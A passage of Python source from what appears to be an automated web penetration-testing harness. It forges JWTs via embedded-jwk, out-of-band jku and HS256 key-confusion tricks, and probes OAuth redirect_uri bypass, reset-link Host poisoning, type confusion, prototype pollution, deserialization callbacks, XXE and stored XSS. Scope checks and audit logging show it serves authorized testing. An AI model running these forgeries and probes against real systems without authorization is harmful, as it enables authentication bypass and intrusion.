        e_nums = e_priv.public_key().public_numbers()
        e_pem = e_priv.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption())
        candidates.append(("jwk_embedded", outputs.forge_jwt_advanced(claims, alg="RS256", extra_headers={"jwk": {"kty": "RSA", "use": "sig", "alg": "RS256", "n": b64u_int(e_nums.n), "e": b64u_int(e_nums.e)}}, rsa_private_pem=e_pem), None))
    except Exception:                                             # noqa: BLE001
        pass
    oob = runtime.get("oob_listener")
    if oob is not None and hasattr(oob, "issue_jwks_token"):
        try:
            j_info = oob.issue_jwks_token(str(task.get("task_id") or "jwt_jku"))
            for jku_u in [j_info["jwks_url"]] + [u for u in (j_info.get("alt_jwks_urls") or j_info.get("alt_callback_urls") or ()) if isinstance(u, str) and u and u != j_info["jwks_url"]][:1]:
                candidates.append(("jku_oob", outputs.forge_jwt_advanced(claims, alg="RS256", extra_headers={"jku": jku_u, "kid": j_info["kid"]}, rsa_private_pem=j_info["private_pem"]), j_info["token"]))
        except Exception:                                         # noqa: BLE001
            pass
    ep_origin = contracts.url_origin(endpoint)
    candidates.extend(("alg_confusion_hs256", outputs.forge_jwt_advanced(claims, alg="HS256", secret=pem_b), None) for pem_b in _fetch_same_origin_rsa_pem_candidates(ep_origin, iso_fn)[:2])

    for vec, f_tok, oob_tok in candidates:
        try:
            r = iso_fn(method, endpoint, headers={"Authorization": "Bearer " + f_tok}, timeout=8, allow_redirects=False, **jwt_req_kw)
        except Exception:                                         # noqa: BLE001
            continue
        if not (isinstance(r_st := getattr(r, "status_code", None), int) and 200 <= r_st < 300):
            continue
        oob_hit, oob_refs = False, []
        if vec == "jku_oob" and oob_tok and oob is not None and hasattr(oob, "poll_token"):
            try:
                if isinstance(pr := oob.poll_token(oob_tok, task_id=str(task.get("task_id") or "jwt_jku"), wait_sec=0.3), dict):
                    oob_hit, oob_refs = bool(pr.get("hit")), [str(x) for x in (pr.get("evidence_refs") or ()) if isinstance(x, str) and x]
            except Exception:                                     # noqa: BLE001
                oob_hit = False
        kc_ref, kln, klp = audit_fn(rundir, method=method, url=endpoint, status=r_st, body=(getattr(r, "text", "") or "")[:400], identity=f"forged:{vec}", source="jwt_keychain", redact_body=True, extra={"vector": vec, "oob_hit": oob_hit})
        ctx = _build_ctx(task, actor_id=f"forged:{vec}", req_method=method, req_url=endpoint, req_headers={"Authorization": "Bearer " + f_tok}, resp=r, runtime=runtime, baseline={"actor": "anonymous", "status": bare_st, "headers": _lower_headers(bare.headers), "body": bare.text or ""}, contrast={"actor": f"forged:{vec}", "status": r_st, "headers": _lower_headers(r.headers), "body": r.text or ""}, extra=extra_ctx_fn({"jwt_keychain": {"vector": vec, "forged": True, "bad_sig_status": bad_st, "oob_hit": oob_hit}}))
        verdict = _pin_task_resource(evidence_assert.assess_evidence("jwt_alg_none", r.text or "", json.dumps({"vector": vec, "forged": True}), r_st, "", context=ctx), endpoint)
        if not (verdict.get("passed") and verdict.get("supported")):
            continue
        ev_refs = [x for x in (bare_ref, bad_ref, *oob_refs, kc_ref) if x]
        att = mk_att(task, method, endpoint, None, r_st, r.text or "", True, str(verdict.get("reason") or ""), source=f"jwt_keychain:{vec}")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=kc_ref or bare_ref, ev_refs=ev_refs, log_path=klp, audit_line=kln)
        if rundir and ep_origin:
            with contextlib.suppress(ValueError, OSError):
                state.record_derived_artifact(rundir, {"kind": "bearer_jwt", "name": f"jwt_{vec}.token", "value": f_tok, "origin": endpoint, "source_task_id": str(task.get("task_id") or ""), "source_ref": kc_ref or bare_ref}, target_origin=ep_origin)
            with contextlib.suppress(Exception):
                auth.register_derived_identity(rundir, {"identity_id": f"derived_jwt_{vec}", "origin": ep_origin, "bearer": f_tok, "claims": claims}, target_origin=ep_origin, reopen_blocked=True)
        return _commit_confirmed_finding(task, [att], attempts_out, attack="jwt_alg_none", endpoint=endpoint, method=method, title=f"JWT 密钥链伪造绕过（{vec}）：{endpoint}", model_evidence=r.text or "", request={"method": method, "url": endpoint, "body": None}, response_short=r.text or "", evidence_ref=kc_ref or bare_ref, evidence_refs=ev_refs, source="harness:jwt_keychain", reason=str(verdict.get("reason") or ""), verdict=verdict)
    return None

def _run_modern_web_diagnostic(task, attack, method, endpoint, parts, q_cands, b_cands, rc, runtime, attempts_out):
    req_fn, audit_fn = runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att, rundir = runtime["harness_attempt_fn"], runtime["attach_audit_fn"], runtime.get("rundir")
    actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
    form_defs = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}

    def _emit(kind_name, req_m, req_u, req_body_str, resp_obj, extra_ctx, refs_list, title_prefix):
        r_st, r_hdrs = getattr(resp_obj, "status_code", None), _lower_headers(getattr(resp_obj, "headers", None))
        r_body = (getattr(resp_obj, "text", None) or "") or (f"Location: {r_hdrs['location']}" if r_hdrs.get("location") else "")
        ctx = _build_ctx(task, actor_id=actor_id, req_method=req_m, req_url=req_u, req_body=req_body_str, resp=resp_obj, runtime=runtime, extra=extra_ctx)
        verdict = _pin_task_resource(evidence_assert.assess_evidence(kind_name, r_body, json.dumps({"method": req_m, "url": req_u, "data": req_body_str or ""}), r_st, json.dumps({"status": r_st, "content_type": r_hdrs.get("content-type", "")}), context=ctx), endpoint)
        passed, supported, why = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
        clean_refs = [r for r in dict.fromkeys(refs_list) if r]
        lead_ref = clean_refs[-1] if clean_refs else None
        att = mk_att(task, req_m, req_u, req_body_str, r_st, r_body, bool(passed and supported), why, source=f"modern:{attack}")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=lead_ref, ev_refs=(clean_refs or None))
        if passed and supported:
            return _commit_confirmed_finding(task, [att], attempts_out, attack=attack, endpoint=endpoint, method=req_m, title=f"{title_prefix}：{endpoint}", model_evidence=r_body, request={"method": req_m, "url": req_u, "body": req_body_str or ""}, response_short=r_body, evidence_ref=lead_ref, evidence_refs=clean_refs, source=f"harness:modern:{attack}", reason=why, verdict=verdict)
        if verdict.get("tier") == evidence_assert.TIER_T2:
            fnd_t2 = _t2_finding_for(task, verdict, attack=attack, endpoint=endpoint, method=req_m, reason=why, evidence_ref=lead_ref, evidence_refs=clean_refs, body=r_body, request_body=req_body_str or "", source=f"harness:modern:{attack}")
            if fnd_t2 is not None:
                _project_assert_fields(att, fnd_t2)
            _append_attempt(att, attempts_out)
            return fnd_t2
        return None

    if attack == "graphql":
        gql_q, json_hdr = '{"query":"{__schema{queryType{name}mutationType{name}types{name kind fields{name}}}}"}', {"Content-Type": "application/json"}
        try:
            gr = req_fn("POST", endpoint, headers=json_hdr, data=gql_q.encode("utf-8"), timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            gr = None
        if gr is None or getattr(gr, "status_code", 0) in (404, 405):
            try:
                gr = req_fn("GET", endpoint.split("?", 1)[0] + "?" + urllib.parse.urlencode({"query": "{__schema{types{name kind fields{name}}}}"}), timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                gr = None
        if gr is None:
            return None
        g_ref, _, _ = audit_fn(rundir, method="POST", url=endpoint, request_body=gql_q, status=getattr(gr, "status_code", None), body=(getattr(gr, "text", "") or "")[:800], source="modern:graphql")
        batch_ok = alias_ok = False
        with contextlib.suppress(Exception):
            br = req_fn("POST", endpoint, headers=json_hdr, data=b'[{"query":"{__typename}"},{"query":"{__typename}"}]', timeout=8, allow_redirects=False)
            batch_ok = getattr(br, "status_code", 0) == 200 and isinstance(bj := json.loads(getattr(br, "text", "") or ""), list) and len(bj) == 2
        with contextlib.suppress(Exception):
            ar = req_fn("POST", endpoint, headers=json_hdr, data=b'{"query":"{a1:__typename a2:__typename a3:__typename}"}', timeout=8, allow_redirects=False)
            adata = aj.get("data") if (getattr(ar, "status_code", 0) == 200 and isinstance(aj := json.loads(getattr(ar, "text", "") or ""), dict) and isinstance(aj.get("data"), dict)) else {}
            alias_ok = all(k in adata for k in ("a1", "a2", "a3"))
        if rundir and getattr(gr, "status_code", 0) == 200:
            with contextlib.suppress(Exception):
                import artifact_ingest as _aing
                _aing.ingest_leaked_artifact(getattr(gr, "text", "") or "", source_url=endpoint, target_origin=contracts.url_origin(endpoint) or "", rundir=rundir, source_ref=g_ref or "")
        if (res_intro := _emit("graphql", "POST", endpoint, gql_q, gr, {"graphql_probe": {"probe_kind": "introspection", "batch_supported": batch_ok, "alias_batch_supported": alias_ok}}, [g_ref], "未授权 GraphQL 内省暴露")) is not None:
            return res_intro
        with contextlib.suppress(Exception):
            import artifact_ingest as _aing
            if _aing.graphql_blind_schema_enabled():
                sug_q = '{"query":"{ userx usersx mex accountx orderx itemx searchx configx }"}'
                if (sr := req_fn("POST", endpoint, headers=json_hdr, data=sug_q.encode("utf-8"), timeout=8, allow_redirects=False)) is not None:
                    s_txt = getattr(sr, "text", "") or ""
                    if len(s_fields := _aing.extract_graphql_field_suggestions(s_txt)) >= 2:
                        s_ref, _, _ = audit_fn(rundir, method="POST", url=endpoint, request_body=sug_q, status=getattr(sr, "status_code", None), body=s_txt[:800], source="modern:graphql_suggestions")
                        return _emit("graphql", "POST", endpoint, sug_q, sr, {"graphql_probe": {"probe_kind": "field_suggestions", "suggested_fields": s_fields, "batch_supported": batch_ok, "alias_batch_supported": alias_ok}}, [g_ref, s_ref], "GraphQL 字段建议未关闭泄露业务 Schema")
        return None

    if attack == "oauth_redirect":
        r_param = next((k for k in q_cands if k.lower() in ("redirect_uri", "redirect_url", "return_to", "callback")), "redirect_uri")
        t_host, iso_req, client_id = (parts.hostname or "example").strip().lower(), (runtime.get("isolated_request_fn") or req_fn), str(form_defs.get("client_id") or "web")
        sm_on = os.environ.get("FX_OAUTH_STATE_MACHINE", "1").strip() != "0"
        cand_redirects = ["https://parallax-canary.invalid/cb", f"https://{t_host}.parallax-canary.invalid/cb"] + ([f"https://{t_host}@parallax-canary.invalid/cb"] if sm_on else [])

        def _oauth_probe(qm_d, src, probe_meta, title_s):
            test_u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(qm_d, doseq=True), ""))
            try:
                resp_o = iso_req("GET", test_u, timeout=8, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                return None
            if resp_o is None:
                return None
            loc = _lower_headers(getattr(resp_o, "headers", None)).get("location", "")
            o_ref, _, _ = audit_fn(rundir, method="GET", url=test_u, status=getattr(resp_o, "status_code", None), body=(getattr(resp_o, "text", "") or "")[:400] if src == "modern:oauth_redirect" else "", source=src, extra={"location": loc})
            return _emit("oauth_redirect", "GET", test_u, "", resp_o, {"oauth_redirect_probe": {**probe_meta, "location": loc}}, [o_ref], title_s)

        for cand_u in cand_redirects:
            qm = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
            qm.setdefault("response_type", "code")
            qm.setdefault("client_id", client_id)
            qm[r_param] = cand_u
            if (fnd := _oauth_probe(qm, "modern:oauth_redirect", {"probe_kind": "redirect_uri_bypass", "canary_host": "parallax-canary.invalid", "param": r_param}, "授权端点 redirect_uri 校验缺陷")) is not None:
                return fnd
        if sm_on:
            same_cb = f"{ep_orig}/callback" if (ep_orig := contracts.url_origin(endpoint) or "") else "http://127.0.0.1/callback"
            if (fnd_ns := _oauth_probe({"response_type": "code", "client_id": client_id, r_param: same_cb}, "modern:oauth_missing_state", {"probe_kind": "missing_state_code_issued", "param": "state"}, "OAuth2/OIDC 授权端点缺失 state 仍签发授权码")) is not None:
                return fnd_ns
            cc_methods = task.get("oidc_code_challenge_methods") or rc.get("oidc_code_challenge_methods") or []
            if any(str(m).upper() == "S256" for m in (cc_methods if isinstance(cc_methods, (list, tuple)) else ())):
                if (fnd_pk := _oauth_probe({"response_type": "code", "client_id": client_id, r_param: same_cb, "state": "parallax_state_ctrl"}, "modern:oauth_pkce_downgrade", {"probe_kind": "pkce_downgrade", "param": "code_challenge"}, "OAuth2/OIDC 授权端点允许降级跳过 PKCE")) is not None:
                    return fnd_pk
        return None

    if attack == "weak_reset_token":
        acct_field = next((k for k in (b_cands if method in contracts.WRITE_METHODS else q_cands) if k.lower() in ("email", "user", "username", "account", "login")), "email")
        payload_r = {acct_field: "noreply-diag@parallax-canary.invalid"}
        try:
            if method in contracts.WRITE_METHODS:
                b_resp, _, b_body_s = _send_write_with_contract(req_fn, task, method, endpoint, payload_r)
                p_resp, _, p_body_s = _send_write_with_contract(req_fn, task, method, endpoint, payload_r, headers={"X-Forwarded-Host": "parallax-canary.invalid"})
            else:
                ru = endpoint.split("?", 1)[0] + "?" + urllib.parse.urlencode(payload_r)
                b_resp, p_resp, b_body_s, p_body_s = req_fn("GET", ru, timeout=8, allow_redirects=False), req_fn("GET", ru, headers={"X-Forwarded-Host": "parallax-canary.invalid"}, timeout=8, allow_redirects=False), "", ""
        except Exception:                                         # noqa: BLE001
            return None
        if p_resp is None:
            return None
        b_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=b_body_s, status=getattr(b_resp, "status_code", None) if b_resp else None, body=(getattr(b_resp, "text", "") or "")[:400] if b_resp else "", source="modern:reset_baseline")
        p_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=p_body_s, status=getattr(p_resp, "status_code", None), body=(getattr(p_resp, "text", "") or "")[:600], source="modern:reset_host_check")
        return _emit("weak_reset_token", method, endpoint, p_body_s, p_resp, {"host_poison_probe": {"canary_host": "parallax-canary.invalid", "baseline_body": getattr(b_resp, "text", "") if b_resp else ""}}, [b_ref, p_ref], "密码重置链接信任外部转发 Host 头")

    if attack == "type_confusion" and method in contracts.WRITE_METHODS:
        fields = (b_cands or ["password", "token"])[:3]
        base_payload = {f: contracts.typed_default_value(f, param_types=param_types, form_defaults=form_defs, as_json=True, fallback="parallax_user") for f in fields}
        target_f = next((f for f in fields if f.lower() in ("password", "pass", "pwd", "token", "code", "otp", "secret")), fields[-1])
        tc_pl = lambda v: st_tc if (st_tc := _structured_write_payload(rc, target_f, v)[0]) is not None else {**base_payload, target_f: v}
        neg_payload = tc_pl("parallax_invalid_ctrl_991")
        try:
            neg_resp = req_fn(method, endpoint, json=neg_payload, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
        if (neg_st := getattr(neg_resp, "status_code", None)) not in (400, 401, 403, 422):
            return None
        neg_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=json.dumps(neg_payload), status=neg_st, body=(getattr(neg_resp, "text", "") or "")[:400], source="modern:type_confusion_ctrl")
        for v_kind, v_val in (("boolean_true", True), ("empty_array", [])):
            cand_pl = tc_pl(v_val)
            cand_s = json.dumps(cand_pl, ensure_ascii=False)
            try:
                tr = req_fn(method, endpoint, json=cand_pl, timeout=8, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                continue
            if tr is not None:
                t_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=cand_s, status=getattr(tr, "status_code", None), body=(getattr(tr, "text", "") or "")[:600], source="modern:type_confusion")
                if (fnd := _emit("type_confusion", method, endpoint, cand_s, tr, {"type_confusion_probe": {"negative_baseline_status": neg_st, "param": target_f, "variant_kind": v_kind}}, [neg_ref, t_ref], f"JSON 字段 {target_f} 类型混淆校验绕过")) is not None:
                    return fnd
        return None

    if attack == "proto_pollution" and method in contracts.WRITE_METHODS:
        nonce = uuid.uuid4().hex[:8]
        ctrl_key, mark_key, proto_field = f"parallax_ctrl_{nonce}", f"parallax_diag_{nonce}", ("_" + "_proto_" + "_")
        ctrl_body, diag_body, jhdr = json.dumps({ctrl_key: "1"}), json.dumps({proto_field: {mark_key: "1"}}), {"Content-Type": "application/json"}
        try:
            cr = req_fn(method, endpoint, headers=jhdr, data=ctrl_body.encode("utf-8"), timeout=8, allow_redirects=False)
            if cr is None or ctrl_key in (getattr(cr, "text", "") or ""):
                return None
            c_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=ctrl_body, status=getattr(cr, "status_code", None), body=(getattr(cr, "text", "") or "")[:400], source="modern:proto_ctrl")
            if (pr := req_fn(method, endpoint, headers=jhdr, data=diag_body.encode("utf-8"), timeout=8, allow_redirects=False)) is None:
                return None
            p_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=diag_body, status=getattr(pr, "status_code", None), body=(getattr(pr, "text", "") or "")[:600], source="modern:proto_check")
            with contextlib.suppress(Exception):
                req_fn(method, endpoint, headers=jhdr, data=json.dumps({proto_field: {}}).encode("utf-8"), timeout=5, allow_redirects=False)
            return _emit("proto_pollution", method, endpoint, diag_body, pr, {"proto_pollution_probe": {"marker_key": mark_key, "control_reflected": False}}, [c_ref, p_ref], "JSON 对象合并未隔离原型键")
        except Exception:                                         # noqa: BLE001
            return None

    if attack == "deserialization":
        oob, oob_tok_info = runtime.get("oob_listener"), None
        if oob is not None and hasattr(oob, "issue_token"):
            with contextlib.suppress(Exception):
                oob_tok_info = oob.issue_token(str(task.get("task_id") or "deser"), kind="deserialization")
        cb_url, tok_id = (oob_tok_info or {}).get("callback_url") or "http://127.0.0.1:9/parallax-diag", (oob_tok_info or {}).get("token") or ""
        try:
            base_r = req_fn(method, endpoint, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            base_r = None
        base_txt = getattr(base_r, "text", "") if base_r is not None else ""
        b_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, status=getattr(base_r, "status_code", None) if base_r else None, body=base_txt[:400], source="modern:deser_baseline")
        diag_json = json.dumps({"$type": "Parallax.DiagnosticCheck", "callback": cb_url})
        try:
            if method in contracts.WRITE_METHODS:
                dr, req_u = req_fn(method, endpoint, headers={"Content-Type": "application/json"}, data=diag_json.encode("utf-8"), timeout=8, allow_redirects=False), endpoint
            else:
                req_u = endpoint.split("?", 1)[0] + "?" + urllib.parse.urlencode({(q_cands or ["data"])[0]: diag_json})
                dr = req_fn("GET", req_u, timeout=8, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
        if dr is None:
            return None
        oob_hit, oob_refs = False, []
        if tok_id and oob is not None and hasattr(oob, "poll_token"):
            with contextlib.suppress(Exception):
                if isinstance(hit_res := oob.poll_token(tok_id, task_id=str(task.get("task_id") or "deser"), wait_sec=0.3), dict):
                    oob_hit = bool(hit_res.get("hit"))
                    oob_refs = [str(r) for r in (hit_res.get("evidence_refs") or ()) if isinstance(r, str) and r.strip()] if isinstance(hit_res.get("evidence_refs"), list) else []
        d_ref, _, _ = audit_fn(rundir, method=method, url=req_u, request_body=diag_json, status=getattr(dr, "status_code", None), body=(getattr(dr, "text", "") or "")[:600], source="modern:deser_check")
        return _emit("deserialization", method, req_u, diag_json, dr, {"deserialization_probe": {"baseline_body": base_txt, "oob_hit": oob_hit, "oob_token": tok_id}}, [r for r in [b_ref, *oob_refs, d_ref] if r], "反序列化输入解析暴露面")
    return None

def xxe_entity_diff_enabled() -> bool:
    return os.environ.get("FX_L2_XXE_ENTITY_DIFF", "1").strip() != "0"

def _xxe_entity_carriers(task: dict, b_cands=None) -> list[tuple[str, str | None]]:
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").lower()
    file_fields = contracts.sanitize_param_names(rc.get("file_fields") or ())
    seed_params = contracts.sanitize_param_names(b_cands) if b_cands is not None else contracts.sanitize_param_names(t.get("focus_params") or ())
    param_cands = list(dict.fromkeys([*seed_params, *contracts.sanitize_param_names(rc.get("body_params") or ()), *(contracts.sanitize_param_names(t.get("need_params") or ()) if b_cands is None else ()), "xml"]))[:2]
    carriers: list[tuple[str, str | None]] = [("multipart", ff) for ff in (file_fields or ["file"])[:2]] if ("multipart" in ct or rc.get("has_file_input") is True or file_fields) else []
    if rc.get("json_like") is True or "json" in ct:
        carriers.extend([*[("json", p) for p in param_cands], ("xml", None)])
    elif "form" in ct or "urlencoded" in ct:
        carriers.extend([*[("form", p) for p in param_cands], ("xml", None)])
    else:
        carriers.extend([("xml", None), *[("json", p) for p in param_cands[:1]]])
    return list(dict.fromkeys(carriers))[:4]

def _run_xxe_entity_diff(task, runtime, *, attempts_out=None, auth_denied_out=None, b_cands=None):
    if not xxe_entity_diff_enabled():
        return None
    endpoint, method = str(task.get("endpoint") or "").strip(), str(task.get("method") or "POST").strip().upper()
    if not endpoint or method not in contracts.WRITE_METHODS or _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(urllib.parse.urlsplit(endpoint).path)):
        return None
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    xml_hdrs, accept_hdrs = {"Content-Type": "application/xml", "Accept": "application/xml, text/xml, */*"}, {"Accept": "application/json, application/xml, text/xml, */*"}
    tok = uuid.uuid4().hex[:8].upper()
    part_a, part_b = f"WSP{tok[:4]}", f"ENT{tok[4:]}"
    marker = part_a + part_b
    xml_plain = f'<?xml version="1.0" encoding="UTF-8"?><r>WSPPLAIN{tok}</r>'
    xml_ent = f'<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY wspa "{part_a}"><!ENTITY wspb "{part_b}">]><r>&wspa;&wspb;</r>'
    xml_neg = f'<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY wspok "{part_a}">]><r>&wspundef{tok.lower()};</r>'

    def _send_xml_carrier(kind_c: str, field_c: str | None, xml_payload: str):
        if kind_c == "json" and field_c:
            body_obj = {field_c: xml_payload}
            return req_fn(method, endpoint, json=body_obj, headers=accept_hdrs, timeout=10, allow_redirects=False), {"Content-Type": "application/json", **accept_hdrs}, json.dumps(body_obj, ensure_ascii=False)
        if kind_c == "form" and field_c:
            body_obj = {field_c: xml_payload}
            return req_fn(method, endpoint, data=body_obj, headers=accept_hdrs, timeout=10, allow_redirects=False), {"Content-Type": "application/x-www-form-urlencoded", **accept_hdrs}, urllib.parse.urlencode(body_obj)
        if kind_c == "multipart" and field_c:
            return req_fn(method, endpoint, files={field_c: ("payload.xml", xml_payload.encode("utf-8"), "application/xml")}, headers=accept_hdrs, timeout=10, allow_redirects=False), dict(accept_hdrs), f"multipart:{field_c}={xml_payload}"
        return req_fn(method, endpoint, data=xml_payload.encode("utf-8"), headers=xml_hdrs, timeout=10, allow_redirects=False), dict(xml_hdrs), xml_payload

    for kind_c, field_c in _xxe_entity_carriers(task, b_cands):
        try:
            base_resp, used_hdrs, _ = _send_xml_carrier(kind_c, field_c, xml_plain)
        except Exception:                                         # noqa: BLE001
            continue
        if base_resp is None:
            continue
        base_st, base_body = getattr(base_resp, "status_code", None), getattr(base_resp, "text", None) or ""
        actor_id = getattr(base_resp, "identity_used", None) or (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
        if isinstance(base_st, int) and base_st in (401, 403):
            if isinstance(auth_denied_out, list):
                auth_denied_out.append(base_st)
            return None
        if isinstance(base_st, int) and base_st in (404, 405, 415):
            continue
        base_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, status=base_st, body=base_body[:600], identity=actor_id, source="xxe_entity_diff_baseline", extra={"carrier": kind_c, "field": field_c})
        try:
            ent_resp, _, ent_sent = _send_xml_carrier(kind_c, field_c, xml_ent)
        except Exception:                                         # noqa: BLE001
            continue
        if ent_resp is None or not (isinstance(ent_st := getattr(ent_resp, "status_code", None), int) and 200 <= ent_st < 300):
            continue
        ent_body = getattr(ent_resp, "text", None) or ""
        if marker in base_body or marker not in ent_body or "<!ENTITY" in ent_body or "<!DOCTYPE" in ent_body:
            continue
        try:
            neg_resp, _, _ = _send_xml_carrier(kind_c, field_c, xml_neg)
        except Exception:                                         # noqa: BLE001
            neg_resp = None
        neg_body, neg_st = (getattr(neg_resp, "text", None) or "", getattr(neg_resp, "status_code", None)) if neg_resp is not None else ("", None)
        if neg_resp is not None and marker in neg_body:
            continue
        ent_ref, eln, elp = audit_fn(rundir, method=method, url=endpoint, status=ent_st, body=ent_body[:600], identity=actor_id, source="xxe_entity_diff", extra={"phase": "internal_entity_expanded", "negative_control_status": neg_st, "carrier": kind_c, "field": field_c})
        neg_ref = audit_fn(rundir, method=method, url=endpoint, status=neg_st, body=neg_body[:300], identity=actor_id, source="xxe_entity_diff_negative")[0] if neg_resp is not None else None
        ev_refs = [r for r in dict.fromkeys((base_ref, ent_ref, neg_ref)) if r]
        req_desc = json.dumps({"method": method, "url": endpoint, "headers": used_hdrs, "data": ent_sent}, ensure_ascii=False)
        ent_rh = json.dumps({"status": ent_st, "content_type": _lower_headers(getattr(ent_resp, "headers", None)).get("content-type", "")}, ensure_ascii=False)
        ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, req_body=ent_sent, resp=ent_resp, baseline={"actor": actor_id, "url": endpoint, "method": method, "status": base_st, "body": base_body, "evidence_ref": base_ref}, runtime=runtime, extra={"xxe_internal_entity": {"marker": marker, "negative_control_clean": True, "carrier": kind_c, "field": field_c}})
        verdict = _pin_task_resource(evidence_assert.assess_evidence("xxe", ent_body, req_desc, ent_st, ent_rh, context=ctx), endpoint)
        passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
        att = mk_att(task, method, endpoint, req_desc, ent_st, ent_body, bool(passed and supported), reason, source="xxe_entity_diff")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=ent_ref or base_ref, ev_refs=(ev_refs or None), log_path=elp, audit_line=eln)
        if not (passed and supported):
            _append_attempt(att, attempts_out)
            continue
        return _commit_confirmed_finding(task, [att], attempts_out, attack="xxe", endpoint=endpoint, method=method, title=f"XXE 实体解析：{endpoint} 展开自定义内部实体", model_evidence=ent_body, request={"method": method, "url": endpoint, "headers": used_hdrs, "data": ent_sent}, response_short=ent_body, evidence_ref=ent_ref or base_ref, evidence_refs=ev_refs, source="harness:param_differential:xxe_entity_diff", reason=reason, verdict=verdict)
    return None

def _run_param_differential_once(task, attempts, runtime, *, attempts_out=None, auth_denied_out=None):
    attack = str(task.get("attack") or "").strip().lower()
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    if not endpoint:
        return None
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    parts = urllib.parse.urlsplit(endpoint)
    obs_q, obs_b, obs_enc = _observed_2xx_attempt_params(attempts, endpoint, method)
    if obs_enc and isinstance(task, dict) and not rc.get("content_type"):
        task = dict(task, _obs_encoding=obs_enc)
    p_info = collect_task_param_candidates(task, endpoint, rundir, obs_q=obs_q, obs_b=obs_b)
    q_cands, b_cands = p_info["q_cands"], p_info["b_cands"]

    def stop_probe(code, reason):
        att = gate_skip_attempt(mk_att, task, code, reason, source="param_differential")
        ref, line, path = audit_fn(rundir, url=endpoint, ok=False, event="probe_skipped", source="param_differential", extra={"task_id": task.get("task_id"), "reason": code})
        attach_att(att, ev_ref=ref, log_path=path, audit_line=line)
        _append_attempt(att, attempts_out)
        return None

    if attack in ("xss", "upload", "file_upload") and (method == "DELETE" or _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(parts.path))):
        return stop_probe("destructive_probe_rejected", "此任务不允许向删除或状态撤销端点发送探针")
    if attack in ("upload", "file_upload"):
        return _run_upload_probe(task, runtime, attempts_out=attempts_out)
    if attack == "xxe" or (attack in ("xxe", "deserialization") and (rc.get("accepts_xml") is True or "xml" in str(rc.get("content_type") or "").lower())):
        if (xxe_f := _run_xxe_entity_diff(task, runtime, attempts_out=attempts_out, auth_denied_out=auth_denied_out, b_cands=b_cands)) is not None or attack == "xxe":
            return xxe_f

    if attack == "xss":
        if os.environ.get("FX_BROWSER_PROBE", "1") != "0" and "browser_job" in runtime:
            if tools.SCOPE_HOSTS:
                try:
                    tools.check_scope(endpoint)
                except (tools.OutOfScope, ValueError):
                    return stop_probe("browser_scope_rejected", "浏览器目标超出授权作用域")
            task_auth = runtime.get("task_auth")
            if isinstance(task_auth, dict) and task_auth.get("origin") and contracts.url_origin(endpoint) != contracts.url_origin(task_auth["origin"]):
                return stop_probe("browser_origin_mismatch", "浏览器任务会话与目标不同源")
            browser_attempts = attempts_out if attempts_out is not None else []
            start = len(browser_attempts)
            if (bf := _browser_xss_probe(task, runtime, attempts_out=browser_attempts)) is not None:
                return bf
            if any(att.get("stop_reason") == "browser_write_stopped" for att in browser_attempts[start:]):
                return None
        if method in contracts.WRITE_METHODS:
            fields = _candidate_stored_write_fields(task, b_cands, max_fields=4)
            pre_pages = _read_readback_pages(req_fn, audit_fn, rundir, _prune_action_readback(discover_readback_candidates(task, endpoint, runtime=runtime), task, endpoint)[:5], "stored_xss_pre", limit=5)

            def _try_stored_xss_field(fld_name, fam, pl, send=req_fn):
                nonce = "parallax_" + uuid.uuid4().hex[:8]
                probe_val = f"{pl} {nonce}"
                if any((pl in (p or {}).get("body", "") or nonce in (p or {}).get("body", "")) for p in pre_pages.values()):
                    return None, False, [], False
                w, used_enc, audit_body = _send_write_with_contract(send, task, method, endpoint, {fld_name: probe_val})
                if w is None:
                    stop_probe("write_response_missing", "写请求未收到响应，停止后续写入")
                    return None, False, [], True
                w_st, w_text = getattr(w, "status_code", None), getattr(w, "text", None) or ""
